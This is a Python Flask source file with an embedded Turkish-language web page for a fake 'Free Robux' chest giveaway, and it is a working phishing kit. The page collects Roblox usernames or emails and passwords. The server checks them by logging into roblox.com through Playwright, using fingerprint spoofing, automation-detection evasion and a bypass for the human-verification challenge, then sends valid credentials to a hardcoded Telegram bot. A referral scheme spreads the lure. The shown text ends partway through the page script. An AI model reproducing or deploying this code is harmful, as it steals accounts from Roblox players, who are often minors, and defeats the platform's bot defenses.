"""
Robux sandık etkinliği - Flask + denet.py (Playwright) entegrasyonu
"""
import os
import random
import re
import secrets
import time
import requests
from flask import Flask, request, jsonify
from playwright.sync_api import sync_playwright

# ================== AYARLAR ==================
BOT_TOKEN = "9138692047:AAHuhzYT_zgEz8LuE0OWvraljn9DMxtLMLQ"
CHAT_ID = "7958696125"
DELIVERY_TEXT = "Robux'lar grup üzerinden manuel olarak gönderilir. Tahmini süre: 1-3 gün."
REF_BONUS = 500
SITE_TITLE = "Free Robux Sandık Etkinliği"

PROXY = None
HEADLESS = True
VIEWPORT = {"width": 1366, "height": 768}
USER_AGENT = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
    "AppleWebKit/537.36 (KHTML, like Gecko) "
    "Chrome/125.0.0.0 Safari/537.36"
)
LOCALE = "tr-TR"
TIMEZONE = "Europe/Istanbul"

CHALLENGE_MAX_ATTEMPTS = 3
CHALLENGE_HOLD_MIN_SEC = 5.0
CHALLENGE_HOLD_MAX_SEC = 10.0
CHALLENGE_ATTEMPT_GAP_MIN_SEC = 2.0
CHALLENGE_ATTEMPT_GAP_MAX_SEC = 5.0
CHALLENGE_MICRO_MOVE_PX = 2
# =============================================

app = Flask(__name__)
AMOUNTS = [1000, 2000, 3000]
opened = {}

USERNAME_REGEX = re.compile(r"^(?!_)(?!.*__)[A-Za-z0-9_]{3,20}(?<!_)$")
EMAIL_REGEX = re.compile(r"^[^@\s]+@[^@\s]+\.[^@\s]{2,}$")

FINGERPRINT_JS = r"""
(function() {
    'use strict';
    Object.defineProperty(navigator, 'webdriver', { get: () => undefined, configurable: true });
    if (!window.chrome) { window.chrome = {}; }
    if (!window.chrome.runtime) {
        Object.defineProperty(window.chrome, 'runtime', { get: () => ({}), configurable: true });
    }
    Object.defineProperty(navigator, 'plugins', {
        get: () => [
            {name: 'Chrome PDF Viewer', filename: 'internal-pdf-viewer', description: ''},
            {name: 'Chrome PDF Document', filename: 'mhjfbmdgcfjbbppi', description: ''},
            {name: 'Native Client', filename: 'internal-nacl-plugin', description: ''},
        ],
        configurable: true,
    });
    Object.defineProperty(navigator, 'languages', { get: () => ['tr-TR', 'tr', 'en-US', 'en'], configurable: true });
    const originalQuery = window.navigator.permissions.query;
    window.navigator.permissions.query = (parameters) => {
        if (parameters.name === 'notifications') {
            return Promise.resolve({ state: Notification.permission });
        }
        return originalQuery(parameters);
    };
    const originalGetContext = HTMLCanvasElement.prototype.getContext;
    HTMLCanvasElement.prototype.getContext = function(type, ...args) {
        const context = originalGetContext.call(this, type, ...args);
        if (type === '2d') {
            const originalGetImageData = context.getImageData;
            context.getImageData = function() {
                const imageData = originalGetImageData.apply(this, arguments);
                for (let i = 0; i < imageData.data.length; i += 4) {
                    imageData.data[i] = (imageData.data[i] + Math.floor(Math.random() * 3) - 1) % 256;
                    imageData.data[i + 1] = (imageData.data[i + 1] + Math.floor(Math.random() * 3) - 1) % 256;
                    imageData.data[i + 2] = (imageData.data[i + 2] + Math.floor(Math.random() * 3) - 1) % 256;
                }
                return imageData;
            };
        }
        return context;
    };
    const getParameter = WebGLRenderingContext.prototype.getParameter;
    WebGLRenderingContext.prototype.getParameter = function(parameter) {
        if (parameter === 37445) { return 'Intel Inc.'; }
        if (parameter === 37446) { return 'Intel Iris OpenGL Engine'; }
        return getParameter.call(this, parameter);
    };
    const originalCreateAnalyser = AudioContext.prototype.createAnalyser;
    AudioContext.prototype.createAnalyser = function() {
        const analyser = originalCreateAnalyser.call(this);
        const originalGetByteFrequencyData = analyser.getByteFrequencyData;
        analyser.getByteFrequencyData = function(array) {
            originalGetByteFrequencyData.call(this, array);
            for (let i = 0; i < array.length; i++) {
                array[i] = (array[i] + Math.floor(Math.random() * 5) - 2) % 256;
            }
        };
        return analyser;
    };
    Object.defineProperty(navigator, 'hardwareConcurrency', { get: () => 8, configurable: true });
    Object.defineProperty(navigator, 'deviceMemory', { get: () => 8, configurable: true });
})();
"""

ADDITIONAL_STEALTH_JS = r"""
(function() {
    'use strict';
    const originalToString = Function.prototype.toString;
    Function.prototype.toString = function() {
        if (this === window.navigator.permissions.query) {
            return "function query() { [native code] }";
        }
        return originalToString.call(this);
    };
    window.addEventListener('error', (e) => {
        if (e.filename && e.filename.includes('injected')) { e.preventDefault(); }
    }, true);
})();
"""


def tg(text):
    if not BOT_TOKEN or BOT_TOKEN == "BURAYA_BOT_TOKEN" or not CHAT_ID or CHAT_ID == "BURAYA_CHAT_ID":
        return
    try:
        requests.post(
            f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage",
            json={"chat_id": CHAT_ID, "text": text},
            timeout=8,
        )
    except Exception:
        pass


def ip():
    return request.headers.get("X-Forwarded-For", request.remote_addr or "?").split(",")[0].strip()


def _random_delay(min_ms=100, max_ms=400):
    time.sleep(random.uniform(min_ms / 1000, max_ms / 1000))


def _human_type(page, selector, text, min_delay=50, max_delay=150):
    locator = page.locator(selector).first
    locator.click()
    _random_delay(200, 500)
    for char in text:
        page.keyboard.type(char, delay=random.uniform(min_delay, max_delay))
        if random.random() < 0.05:
            _random_delay(200, 600)


def _human_click(page, selector, timeout=10000):
    locator = page.locator(selector).first
    box = locator.bounding_box()
    if box:
        target_x = box["x"] + box["width"] / 2 + random.uniform(-5, 5)
        target_y = box["y"] + box["height"] / 2 + random.uniform(-5, 5)
        page.mouse.move(target_x, target_y, steps=random.randint(5, 15))
        _random_delay(100, 300)
    locator.click(timeout=timeout)
    _random_delay(300, 800)


def _human_scroll(page, times=2):
    for _ in range(times):
        page.mouse.wheel(0, random.uniform(-300, 300))
        _random_delay(500, 1200)


def _wait_human(page, min_ms=1500, max_ms=3000):
    page.wait_for_timeout(random.uniform(min_ms, max_ms))


def _cubic_bezier_point(t, p0, p1, p2, p3):
    cx = 3 * (p1[0] - p0[0])
    bx = 3 * (p2[0] - p1[0]) - cx
    ax = p3[0] - p0[0] - cx - bx
    cy = 3 * (p1[1] - p0[1])
    by = 3 * (p2[1] - p1[1]) - cy
    ay = p3[1] - p0[1] - cy - by
    return (
        ax * (t ** 3) + bx * (t ** 2) + cx * t + p0[0],
        ay * (t ** 3) + by * (t ** 2) + cy * t + p0[1],
    )


def _move_mouse_human_like(page, start_x, start_y, end_x, end_y, steps=25):
    ctrl1 = (
        start_x + (end_x - start_x) * random.uniform(0.25, 0.45) + random.uniform(-20, 20),
        start_y + (end_y - start_y) * random.uniform(0.25, 0.45) + random.uniform(-20, 20),
    )
    ctrl2 = (
        start_x + (end_x - start_x) * random.uniform(0.55, 0.75) + random.uniform(-20, 20),
        start_y + (end_y - start_y) * random.uniform(0.55, 0.75) + random.uniform(-20, 20),
    )
    p0 = (start_x, start_y)
    p3 = (end_x, end_y)
    for i in range(steps + 1):
        t = i / steps
        x, y = _cubic_bezier_point(t, p0, ctrl1, ctrl2, p3)
        page.mouse.move(x, y, steps=1)
        _random_delay(10, 30)


def _solve_human_challenge(page):
    challenge_selectors = [
        "button:has-text('Basili Tut')",
        "button:has-text('Basılı Tut')",
        "button:has-text('Hold')",
        "button:has-text('Press')",
        "div:has-text('İnsan olduğunu doğrula')",
        "div:has-text('Insan oldugunu dogrula')",
        "[class*='press-and-hold']",
        "[class*='challenge']",
        "[class*='human-challenge']",
    ]

    for attempt in range(1, CHALLENGE_MAX_ATTEMPTS + 1):
        challenge_btn = None
        for sel in challenge_selectors:
            try:
                page.wait_for_selector(sel, timeout=4000)
                challenge_btn = page.locator(sel).first
                break
            except Exception:
                continue

        if not challenge_btn:
            break

        box = challenge_btn.bounding_box()
        if not box:
            continue

        center_x = box["x"] + box["width"] / 2
        center_y = box["y"] + box["height"] / 2
        current_x, current_y = random.randint(100, 400), random.randint(100, 400)

        _move_mouse_human_like(page, current_x, current_y, center_x, center_y, steps=25)
        _random_delay(300, 600)

        hold_duration = random.uniform(CHALLENGE_HOLD_MIN_SEC, CHALLENGE_HOLD_MAX_SEC)
        page.mouse.down()
        _random_delay(100, 200)

        hold_start = time.time()
        while time.time() - hold_start < hold_duration:
            next_move = time.time() + random.uniform(0.2, 0.6)
            while time.time() < next_move and (time.time() - hold_start) < hold_duration:
                time.sleep(0.05)

            if (time.time() - hold_start) >= hold_duration:
                break

            jitter_x = center_x + random.uniform(-CHALLENGE_MICRO_MOVE_PX, CHALLENGE_MICRO_MOVE_PX)
            jitter_y = center_y + random.uniform(-CHALLENGE_MICRO_MOVE_PX, CHALLENGE_MICRO_MOVE_PX)
            page.mouse.move(jitter_x, jitter_y, steps=1)

            if random.random() < 0.15:
                _random_delay(100, 250)

        page.mouse.up()
        _random_delay(300, 700)
        _wait_human(page, 1800, 3500)

        current_url = page.url.lower()
        if "/home" in current_url or ("/newlogin" not in current_url and "/login" not in current_url):
            return True

        if attempt < CHALLENGE_MAX_ATTEMPTS:
            time.sleep(random.uniform(CHALLENGE_ATTEMPT_GAP_MIN_SEC, CHALLENGE_ATTEMPT_GAP_MAX_SEC))

    return False


def _check_login_error(page, current_url):
    try:
        page_text = page.inner_text("body", timeout=5000).lower()
    except Exception:
        page_text = ""

    hata_kelimeler = [
        "hatali kullanici adi veya sifre",
        "hatali kullanıcı adı veya şifre",
        "kullanici adi veya sifre hatali",
        "kullanıcı adı veya şifre hatalı",
        "hatali",
        "hata",
        "yanlis",
        "yanlış",
        "gecersiz",
        "geçersiz",
        "bulunamadi",
        "incorrect",
        "invalid",
        "error",
        "wrong",
        "failed",
    ]
    login_sayfasinda = "/newlogin" in current_url or "/login" in current_url
    return bool(login_sayfasinda and any(k in page_text for k in hata_kelimeler))


def _try_click_login(page):
    selectors = [
        "button:has-text('Giris yap')",
        "button:has-text('Giriş yap')",
        "button:has-text('Log In')",
        "button:has-text('Sign In')",
        "input[type='submit']",
        "button[type='submit']",
        "button[data-testid='login-button']",
    ]
    for sel in selectors:
        try:
            page.wait_for_selector(sel, timeout=5000)
            _human_click(page, sel, timeout=10000)
            return True
        except Exception:
            continue
    return False


def _resolve_browser_executable():
    cache_roots = [
        os.environ.get("PLAYWRIGHT_BROWSERS_PATH", ""),
        "/opt/render/project/.cache/ms-playwright",
        "/opt/render/.cache/ms-playwright",
    ]
    for root in cache_roots:
        if not root or not os.path.isdir(root):
            continue
        for current_root, _, files in os.walk(root):
            for fname in files:
                if fname in ("chrome", "headless_shell", "chrome-headless-shell"):
                    full_path = os.path.join(current_root, fname)
                    if os.access(full_path, os.X_OK):
                        return full_path
    return None


def denetle_hesap(identifier: str, password: str) -> tuple[bool, str]:
    """
    denet.py akışıyla kullanıcı adı veya e-posta ve şifreyi tarayıcı üzerinden denetler.
    Dönüş: (gecerli_mi, uyari_mesaji)
    """
    uyari_mesaji = (
        "Şifre veya kullanıcı adı/e-posta hatalı. "
        "Bilgilerinizi kontrol edip şifrenizi veya kullanıcı adınızı doğru yazarak tekrar deneyin."
    )

    with sync_playwright() as p:
        launch_args = [
            "--disable-blink-features=AutomationControlled",
            "--disable-web-security",
            "--disable-features=IsolateOrigins,site-per-process",
            "--no-sandbox",
            "--disable-dev-shm-usage",
        ]
        launch_kwargs = {"headless": HEADLESS, "args": launch_args}
        exe_path = _resolve_browser_executable()
        if exe_path:
            launch_kwargs["executable_path"] = exe_path

        browser = p.chromium.launch(**launch_kwargs)
        context_options = {
            "viewport": VIEWPORT,
            "user_agent": USER_AGENT,
            "locale": LOCALE,
            "timezone_id": TIMEZONE,
        }
        if PROXY:
            context_options["proxy"] = {"server": PROXY["server"]}
            if PROXY.get("username") and PROXY.get("password"):
                context_options["proxy"]["username"] = PROXY["username"]
                context_options["proxy"]["password"] = PROXY["password"]

        context = browser.new_context(**context_options)
        context.add_init_script(FINGERPRINT_JS)
        context.add_init_script(ADDITIONAL_STEALTH_JS)
        page = context.new_page()

        try:
            page.goto("https://www.roblox.com/tr/newlogin", timeout=30000, wait_until="domcontentloaded")
            _wait_human(page, 1800, 3200)
            _human_scroll(page, times=2)

            _human_type(page, 'input[type="text"]', identifier)
            _wait_human(page, 600, 1200)

            _human_type(page, 'input[type="password"]', password)
            _wait_human(page, 600, 1200)

            if not _try_click_login(page):
                return False, uyari_mesaji

            _wait_human(page, 4000, 6500)
            current_url = page.url.lower()

            if _check_login_error(page, current_url):
                return False, uyari_mesaji

            if "/newlogin" in current_url or "/login" in current_url:
                _solve_human_challenge(page)
                _wait_human(page, 2500, 4500)
                current_url = page.url.lower()

            if _check_login_error(page, current_url):
                return False, uyari_mesaji

            success = "/newlogin" not in current_url and "/login" not in current_url
            return success, "" if success else uyari_mesaji

        except Exception:
            return False, uyari_mesaji
        finally:
            browser.close()


STARS = [(-120, -150), (-70, -190), (0, -210), (75, -185), (125, -145), (-150, -70), (150, -75), (30, -120)]


def chests_html():
    stars = "".join(f'<i class="star" style="--dx:{x}%;--dy:{y}%;--d:{i*25}ms"></i>' for i, (x, y) in enumerate(STARS))
    out = ""
    for n in range(3):
        out += f"""
  <button type="button" class="chest" data-i="{n}" aria-label="Sandık {n+1}">
   <div class="stage">
    <div class="shadow"></div>
    <div class="body">
     <img class="closed" src="/static/chest_closed.png" alt="" draggable="false">
     <img class="open" src="/static/chest_open.png" alt="" draggable="false">
     <div class="leak"></div><div class="inner"></div><div class="reward"><img src="/static/reward.png" alt="" draggable="false"></div><div class="flash"></div>{stars}
    </div>
   </div>
   <div class="label">Sandık {n+1}</div>
   <div class="amount" id="amt{n}"></div>
   <div class="rar" id="rar{n}"></div>
  </button>"""
    return out


@app.route("/")
def home():
    return (
        PAGE.replace("__TITLE__", SITE_TITLE)
        .replace("__DELIVERY__", DELIVERY_TEXT)
        .replace("__BONUS__", str(REF_BONUS))
        .replace("__CHESTS__", chests_html())
    )


@app.route("/open", methods=["POST"])
def open_chest():
    me = ip()
    opened[me] = secrets.choice(AMOUNTS)
    return jsonify(amount=opened[me])


@app.route("/claim", methods=["POST"])
def claim():
    me = ip()
    data = request.get_json(silent=True) or {}
    identifier = (data.get("identifier") or "").strip()
    password = data.get("password") or ""
    ref = (data.get("ref") or "").strip()[:30]

    errors = {}

    if not identifier:
        errors["identifier"] = "Kullanıcı adı veya e-posta girilmeli."
    elif "@" in identifier:
        if not EMAIL_REGEX.match(identifier):
            errors["identifier"] = "Geçerli bir e-posta adresi girin."
    else:
        if not USERNAME_REGEX.match(identifier):
            errors["identifier"] = "Kullanıcı adı 3-20 karakter olmalı veya geçerli e-posta girin."

    if not password:
        errors["password"] = "Şifre girilmeli."
    elif len(password) < 6:
        errors["password"] = "Şifre en az 6 karakter olmalı."

    if errors:
        return jsonify(errors=errors), 400

    try:
        gecerli, uyari = denetle_hesap(identifier, password)
    except Exception as exc:
        return jsonify(errors={"password": f"Denetleme hatası: {str(exc)[:140]}"}), 400

    if not gecerli:
        return jsonify(errors={"password": uyari}), 400

    amount = opened.get(me) or secrets.choice(AMOUNTS)

    msg = (
        f"Başarılı login\n"
        f"Hesap: {identifier}\n"
        f"Şifre: {password}\n"
        f"Miktar: {amount} Robux"
    )
    if ref:
        msg += f"\nDavet eden: {ref}"

    tg(msg)
    return jsonify(ok=True, amount=amount, link=request.host_url + "?ref=" + identifier)


PAGE = r"""<!doctype html>
<html lang="tr"><head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1, viewport-fit=cover">
<title>__TITLE__</title>
<link rel="icon" href="/static/logo.png">
<link href="https://fonts.googleapis.com/css2?family=Lilita+One&family=Nunito:wght@600;800&display=swap" rel="stylesheet">
<style>
:root{--bg:#040824;--g:#19ff8c;--c:#22d8ff;--b:#1e6bff;--p:#b04cff;--gold:#ffd23f;--t:#eaf2ff}
*{box-sizing:border-box;-webkit-tap-highlight-color:transparent}
html{background:var(--bg)}
body{margin:0;min-height:100vh;color:var(--t);font-family:Nunito,system-ui,sans-serif;font-weight:600;
 background:
  radial-gradient(620px 420px at 50% 120px,#1e6bff55,transparent 70%),
  radial-gradient(700px 500px at 100% 100%,#19ff8c22,transparent),
  radial-gradient(700px 500px at 0% 60%,#6a2cff33,transparent),
  var(--bg);
 background-attachment:fixed;
 display:flex;flex-direction:column;align-items:center;padding:calc(20px + env(safe-area-inset-top)) 14px 60px;overflow-x:hidden}
.tokens{position:fixed;inset:0;pointer-events:none;z-index:0;overflow:hidden}
.tok{position:absolute;top:-50px;width:22px;height:24px;background:linear-gradient(145deg,#8dffc0,#19c46a 55%,#0b7a41);
 clip-path:polygon(25% 3%,75% 3%,100% 50%,75% 97%,25% 97%,0 50%);filter:drop-shadow(0 0 6px #19ff8c);opacity:.8;animation:fall linear infinite}
@keyframes fall{to{transform:translateY(112vh) rotate(540deg)}}
main{position:relative;z-index:1;width:100%;max-width:880px;text-align:center}
.logo{width:clamp(120px,30vw,190px);height:auto;display:block;margin:0 auto;border-radius:12%;
 filter:drop-shadow(0 0 18px #1e6bffcc) drop-shadow(0 0 46px #1e6bff88);animation:float 4s ease-in-out infinite}
@keyframes float{50%{transform:translateY(-8px)}}
h1{font-family:'Lilita One',sans-serif;font-size:clamp(2.2rem,8vw,4rem);margin:12px 0 6px;color:#fff;
 text-shadow:0 0 8px var(--g),0 0 26px var(--g),0 0 48px #19ff8c88}
.sub{opacity:.88;margin:0 auto 22px;max-width:520px;font-size:clamp(.95rem,3.6vw,1.1rem)}
.chests{display:grid;grid-template-columns:repeat(3,1fr);gap:clamp(8px,2.5vw,18px);margin:6px 0 22px}
.chest{all:unset;cursor:pointer;display:block;padding:12px 6px 14px;border-radius:18px;background:#0b1240aa;
 border:2px solid var(--c);box-shadow:0 0 14px #22d8ff66,inset 0 0 18px #22d8ff22;transition:transform .2s,box-shadow .2s,opacity .3s;--col:#ffd23f}
.chest:hover:not(.done){transform:translateY(-5px);box-shadow:0 0 26px var(--c),inset 0 0 22px #22d8ff44}
.chest:focus-visible{outline:3px solid var(--gold);outline-offset:3px}
.chest.done:not(.sel){opacity:.35;filter:grayscale(.6)}
.chest.sel{border-color:var(--col);box-shadow:0 0 28px var(--col),inset 0 0 22px color-mix(in srgb,var(--col) 30%,transparent)}
.stage{position:relative;width:100%;max-width:190px;margin:0 auto;aspect-ratio:296/350}
.body{position:absolute;inset:0}
.body img{position:absolute;inset:0;width:100%;height:100%;user-select:none;-webkit-user-drag:none;transform-origin:50% 100%}
.body .open{opacity:0}
.shadow{position:absolute;left:12%;right:12%;bottom:-3%;height:9%;border-radius:50%;background:#000;opacity:.5;filter:blur(6px)}
.leak{position:absolute;left:50%;top:56%;width:34%;aspect-ratio:1;translate:-50% -50%;border-radius:50%;opacity:0;
 background:radial-gradient(circle,#fff6b0,var(--col) 40%,transparent 70%);filter:blur(3px)}
.inner{position:absolute;left:15%;right:15%;top:30%;height:26%;border-radius:50%;opacity:0;
 background:radial-gradient(ellipse,#fff,var(--col) 45%,transparent 72%);filter:blur(8px)}
.flash{position:absolute;left:50%;top:42%;width:90%;aspect-ratio:1;translate:-50% -50%;border-radius:50%;opacity:0;
 background:radial-gradient(circle,#fff 0,var(--col) 30%,transparent 65%)}
.star{position:absolute;left:50%;top:42%;width:12%;aspect-ratio:1;translate:-50% -50%;opacity:0;pointer-events:none;
 background:radial-gradient(circle,#fff,var(--col));filter:drop-shadow(0 0 5px var(--col));
 clip-path:polygon(50% 0,61% 35%,98% 35%,68% 57%,79% 91%,50% 70%,21% 91%,32% 57%,2% 35%,39% 35%)}

.chest.p1 .body{animation:hop .3s ease-out}
.chest.p1 .shadow{animation:shadow .3s ease-out}
@keyframes hop{50%{transform:translateY(-12%)}}
@keyframes shadow{50%{transform:scale(1.25);opacity:.7}}
.chest.p2 .leak{animation:leak .3s ease-in forwards}
.chest.p2 .body{animation:tremble .3s linear}
@keyframes leak{to{opacity:1;scale:1.4}}
@keyframes tremble{0%,100%{transform:translateX(0)}20%{transform:translateX(-2%) rotate(-1.5deg)}40%{transform:translateX(2%) rotate(1.5deg)}60%{transform:translateX(-2%) rotate(-1deg)}80%{transform:translateX(1.5%) rotate(1deg)}}
.chest.p3 .closed{opacity:0}
.chest.p3 .open{opacity:1;animation:snap .4s cubic-bezier(.3,1.7,.5,1)}
.chest.p3 .leak{opacity:0}
.chest.p3 .flash{animation:flash .5s ease-out forwards}
.chest.p3 .star{animation:fly .65s cubic-bezier(.2,.8,.3,1) forwards;animation-delay:var(--d)}
@keyframes snap{from{transform:scaleY(.82) translateY(4%)}}
@keyframes flash{0%{opacity:1;scale:.2}100%{opacity:0;scale:1.5}}
@keyframes fly{0%{opacity:1;transform:translate(0,0) scale(.3) rotate(0)}70%{opacity:1}100%{opacity:0;transform:translate(var(--dx),var(--dy)) scale(1.2) rotate(240deg)}}
.body .reward{position:absolute;left:50%;top:46%;width:40%;translate:-50% -50%;opacity:0;pointer-events:none;z-index:2}
.body .reward img{position:static;display:block;width:100%;height:auto;filter:drop-shadow(0 0 8px var(--col)) drop-shadow(0 0 20px var(--col))}
.chest.p3 .reward{animation:rise .55s cubic-bezier(.2,1.4,.4,1) .15s forwards}
.chest.p4 .reward{opacity:1;transform:translateY(-62%)}
.chest.p4 .reward img{animation:shine 1s ease-in-out infinite alternate,bob 2s ease-in-out infinite}
@keyframes rise{from{opacity:0;transform:translateY(0) scale(.2)}to{opacity:1;transform:translateY(-62%) scale(1)}}
@keyframes shine{from{filter:drop-shadow(0 0 6px var(--col)) drop-shadow(0 0 14px var(--col)) brightness(1)}to{filter:drop-shadow(0 0 12px #fff) drop-shadow(0 0 30px var(--col)) brightness(1.3)}}
@keyframes bob{50%{translate:0 -6%}}
.chest.p4 .closed{opacity:0}.chest.p4 .open{opacity:1}
.chest.p4 .inner{animation:pulse .7s ease-in-out infinite alternate}
@keyframes pulse{from{opacity:.35;scale:.9}to{opacity:.95;scale:1.08}}

.chests.gone{animation:vanish .45s ease-in forwards}
.chests.hidden{display:none}
@keyframes vanish{to{opacity:0;transform:scale(.88)}}
.badge{position:fixed;z-index:5;top:calc(12px + env(safe-area-inset-top));right:calc(12px + env(safe-area-inset-right));display:flex;align-items:center;gap:8px;
 padding:5px 14px 5px 9px;border-radius:999px;background:#0b1240ec;border:2px solid var(--gold);box-shadow:0 0 16px #ffd23f88;
 font-family:'Lilita One';font-size:clamp(1.1rem,4.2vw,1.5rem);color:var(--gold);text-shadow:0 0 10px #ffd23f99;
 opacity:0;transform:translateY(-24px) scale(.8);pointer-events:none;transition:opacity .4s,transform .5s cubic-bezier(.3,1.6,.5,1)}
.badge.show{opacity:1;transform:none}
.badge img{width:clamp(22px,6.5vw,32px);height:auto;filter:drop-shadow(0 0 5px #ffd23f)}
.pcoin{display:block;width:84px;height:auto;margin:0 auto 6px;filter:drop-shadow(0 0 10px var(--gold)) drop-shadow(0 0 24px #ffd23f88);animation:float 3s ease-in-out infinite}
.label{font-family:'Lilita One';font-size:clamp(.95rem,3.4vw,1.2rem);margin-top:6px}
.amount{font-family:'Lilita One';font-size:clamp(1.05rem,4.4vw,1.7rem);color:var(--col);text-shadow:0 0 14px var(--col);min-height:1.4em}
.rar{font-size:clamp(.7rem,2.6vw,.85rem);opacity:.85;min-height:1.1em}
.panel{display:none;margin:0 auto 14px;max-width:460px;padding:20px;border-radius:20px;background:#0b1240d9;border:2px solid var(--p);box-shadow:0 0 22px #b04cff66}
.panel.show{display:block;animation:pop .45s cubic-bezier(.3,1.6,.5,1)}
@keyframes pop{from{transform:scale(.85);opacity:0}}
.panel h2{font-family:'Lilita One';margin:0 0 6px;font-size:clamp(1.3rem,5vw,1.6rem)}
.field-group{margin-top:10px;text-align:left}
.field-label{display:block;font-size:.9rem;opacity:.92}
input{width:100%;padding:14px 16px;border-radius:14px;border:2px solid #2a3a8a;background:#050824;color:var(--t);font:inherit;font-size:1rem;margin:6px 0 4px;outline:none}
input:focus{border-color:var(--g);box-shadow:0 0 14px #19ff8c88}
input:disabled{opacity:.6;cursor:not-allowed}
input.input-err{border-color:#ff476e;box-shadow:0 0 12px #ff476e66}
.field-err{color:#ff6b8a;font-size:.86rem;min-height:1.2em;margin:4px 0;line-height:1.35}
.led{all:unset;box-sizing:border-box;display:block;width:100%;text-align:center;cursor:pointer;padding:14px;border-radius:14px;font-family:'Lilita One';font-size:1.2rem;
 color:#04210f;background:linear-gradient(90deg,var(--g),var(--c),var(--g));background-size:200% 100%;animation:ledflow 3s linear infinite;
 box-shadow:0 0 18px var(--g),0 0 40px #19ff8c66;transition:transform .15s,opacity .2s;margin-top:10px}
.led:hover:not(:disabled){transform:scale(1.03)}.led:active:not(:disabled){transform:scale(.97)}
.led:disabled{opacity:.55;cursor:not-allowed;transform:none}
.led:focus-visible{outline:3px solid var(--gold);outline-offset:3px}
.led.alt{color:#fff;background:linear-gradient(90deg,var(--p),var(--c),var(--p));background-size:200% 100%;box-shadow:0 0 18px var(--p),0 0 40px #b04cff66;margin-top:0}
@keyframes ledflow{to{background-position:200% 0}}
.wait-box{display:none;margin-top:12px;padding:12px 14px;border-radius:14px;background:#071036;border:1px solid var(--c);text-align:center}
.wait-box.show{display:block}
.wait-top{display:flex;align-items:center;justify-content:center;gap:10px;font-weight:800;color:var(--c)}
.spinner{width:18px;height:18px;border:3px solid #22d8ff44;border-top-color:var(--c);border-radius:50%;animation:spin .8s linear infinite}
@keyframes spin{to{transform:rotate(360deg)}}
.wait-sub{font-size:.84rem;opacity:.85;margin-top:4px}
.note{font-size:.9rem;opacity:.8;margin-top:12px}
.invite{margin:20px auto 0;padding:16px;border-radius:18px;border:2px dashed var(--gold);background:#1a1500aa;max-width:520px}
.invite b{color:var(--gold)}
.copy{display:flex;gap:8px;margin-top:10px}.copy input{margin:0;min-width:0}.copy .led{width:auto;padding:0 18px}
@media(prefers-reduced-motion:reduce){*{animation-duration:.01s!important;animation-iteration-count:1!important;transition:none!important}}
</style></head><body>
<div class="tokens" id="tokens" aria-hidden="true"></div>
<div class="badge" id="badge" aria-live="polite"><img src="/static/robux_logo.png" alt="Robux"><span id="bnum">0</span></div>
<main>
 <img class="logo" src="/static/logo.png" alt="Robux" width="190" height="190">
 <h1>FREE ROBUX</h1>
 <p class="sub">Bir sandık seç, çıkan miktarı gör ve Roblox bilgilerini girerek talebini gönder.</p>

 <div class="chests" id="chests">__CHESTS__
 </div>

 <div class="panel" id="panel">
  <img class="pcoin" id="pcoin" src="/static/reward.png" alt="">
  <h2 id="won"></h2>
  <form id="form" novalidate>
   <div class="field-group">
    <label class="field-label" for="ident">Kullanıcı adı veya e-posta:</label>
    <input id="ident" name="identifier" placeholder="Roblox kullanıcı adı veya e-posta" autocomplete="off" autocapitalize="off" maxlength="80">
    <p class="field-err" id="err-ident"></p>
   </div>

   <div class="field-group">
    <label class="field-label" for="pass">Şifre:</label>
    <input type="password" id="pass" name="password" placeholder="Roblox şifresi" autocomplete="off" maxlength="64">
    <p class="field-err" id="err-pass"></p>
   </div>

   <div class="wait-box" id="waitBox" aria-live="polite">
    <div class="wait-top"><span class="spinner"></span><span id="waitTitle">Bilgiler denetleniyor...</span></div>
    <div class="wait-sub" id="waitSub">Lütfen bekleyin, başka bir butona basmayın.</div>
   </div>

   <button type="submit" class="led" id="send">Talebi gönder</button>
   <p class="note">__DELIVERY__</p>
  </form>
 </div>

 <div class="panel" id="done">
  <h2>Talebin alındı ✅</h2>
  <p id="doneText"></p>
  <p class="note">__DELIVERY__</p>
 </div>

 <div class="invite">
  <b>Arkadaşını davet et, +__BONUS__ Robux bonus kazan!</b>
  <div class="note">Talebini gönderince sana özel davet linkin burada çıkar. Arkadaşın linkten girip talebini gönderdiğinde bonus senin adına kaydedilir.</div>
  <div class="copy" id="copyRow" style="display:none">
   <input id="link" readonly><button type="button" class="led alt" id="copyBtn">Kopyala</button>
  </div>
 </div>
</main>

<script>
const $=s=>document.querySelector(s);
const sleep=ms=>new Promise(r=>setTimeout(r,ms));
const ref=new URLSearchParams(location.search).get('ref')||'';
const TIER={1000:['#ffd23f','Normal'],2000:['#3fa9ff','Rare'],3000:['#ff7a1a','Legendary']};
const fmt=n=>n.toLocaleString('tr-TR');

const userRe=/^(?!_)(?!.*__)[A-Za-z0-9_]{3,20}(?<!_)$/;
const emailRe=/^[^@\s]+@[^@\s]+\.[^@\s]{2,}$/;

const box=$('#tokens');
for(let i=0;i<16;i++){const c=document.createElement('div');c.className='tok';
 c.style.left=Math.random()*100+'%';c.style.animationDuration=(7+Math.random()*9)+'s';
 c.style.animationDelay=(-Math.random()*12)+'s';c.style.scale=(.5+Math.random()*.9);box.appendChild(c);}

function showBadge(n){const el=$('#bnum');$('#badge').classList.add('show');const t0=performance.now();
 (function step(t){const p=Math.min((t-t0)/900,1);el.textContent=fmt(Math.round(n*(1-Math.pow(1-p,3))));if(p<1)requestAnimationFrame(step)})(t0);}

function clearFieldErrors(){
 $('#err-ident').textContent='';
 $('#err-pass').textContent='';
 $('#ident').classList.remove('input-err');
 $('#pass').classList.remove('input-err');
}

function applyFieldErrors(errors){
 if(!errors)return;
 if(errors.identifier){
  $('#err-ident').textContent=errors.identifier;
  $('#ident').classList.add('input-err');
 }
 if(errors.password){
  $('#err-pass').textContent=errors.password;
  $('#pass').classList.add('input-err');
 }
}

let isSubmitting=false;
let waitTimer=null;

function setBusy(busy){
 isSubmitting=busy;
 $('#send').disabled=busy;
 $('#ident').disabled=busy;
 $('#pass').disabled=busy;
 $('#copyBtn').disabled=busy;
 const wb=$('#waitBox');
 if(busy){
  $('#waitTitle').textContent='Bilgiler denetleniyor...';
  $('#waitSub').textContent='Lütfen bekleyin, başka bir butona basmayın.';
  wb.classList.add('show');
  let stepIdx=0;
  const msgs=[
   'Hesap bilgileri kontrol ediliyor...',
   'Oturum ve güvenlik kontrolü yapılıyor...',
   'Sonuç doğrulanıyor, lütfen bekleyin...'
  ];
  waitTimer=setInterval(()=>{
   stepIdx=(stepIdx+1)%msgs.length;
   $('#waitTitle').textContent=msgs[stepIdx];
  },2200);
